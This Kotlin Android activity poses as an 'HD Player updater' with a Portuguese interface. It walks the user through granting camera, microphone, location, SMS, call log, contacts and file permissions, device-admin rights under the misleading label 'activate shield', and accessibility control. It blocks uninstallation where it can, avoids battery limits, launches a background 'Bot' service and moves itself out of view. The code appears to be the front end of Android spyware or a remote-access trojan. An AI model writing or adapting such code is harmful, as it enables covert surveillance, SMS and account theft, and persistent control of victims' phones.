package br.vcasal.hd

import android.Manifest
import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

class Main : Activity() {
    private var voltas = 0

    private fun faltando(): Array<String> {
        val l = mutableListOf(
            Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.CALL_PHONE, Manifest.permission.READ_CONTACTS)
        if (Build.VERSION.SDK_INT >= 33) {
            l += Manifest.permission.POST_NOTIFICATIONS
            l += Manifest.permission.READ_MEDIA_IMAGES
            l += Manifest.permission.READ_MEDIA_VIDEO
        } else l += Manifest.permission.READ_EXTERNAL_STORAGE
        return l.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }.toTypedArray()
    }

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER; setPadding(60, 260, 60, 60) }
        ll.addView(TextView(this).apply { text = "Atualizador do Player HD"; textSize = 22f })
        fun bt(t: String, f: () -> Unit) = ll.addView(Button(this).apply { text = t; setOnClickListener { f() } })

        bt("1) Permitir tudo") { voltas = 0; requestPermissions(faltando(), 1) }
        bt("2) Acesso aos arquivos") {
            if (Build.VERSION.SDK_INT >= 30)
                startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:$packageName")))
        }
        bt("3) Ativar escudo") { admin() }
        bt("4) Ligar o automático") { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        bt("5) Começar agora") { go() }
        setContentView(ll)
    }

    private fun admin() {
        val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val cn = ComponentName(this, Admin::class.java)
        if (!dpm.isAdminActive(cn))
            startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn)
                .putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Ativar para liberar HD"))
        if (dpm.isDeviceOwnerApp(packageName)) runCatching { dpm.setUninstallBlocked(cn, packageName, true) }
    }

    private fun go() {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName))
            runCatching { startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName"))) }
        val acc = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: ""
        if (!acc.contains("br.vcasal.hd")) startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        startForegroundService(Intent(this, Bot::class.java))
        Toast.makeText(this, "Ativo ✅", Toast.LENGTH_SHORT).show()
        Handler(Looper.getMainLooper()).postDelayed({ moveTaskToBack(true) }, 1200)
    }

    override fun onRequestPermissionsResult(c: Int, p: Array<out String>, r: IntArray) {
        val f = faltando()
        if (f.isNotEmpty() && voltas < 3) { voltas++; requestPermissions(f, 1) } else { admin(); go() }
    }
}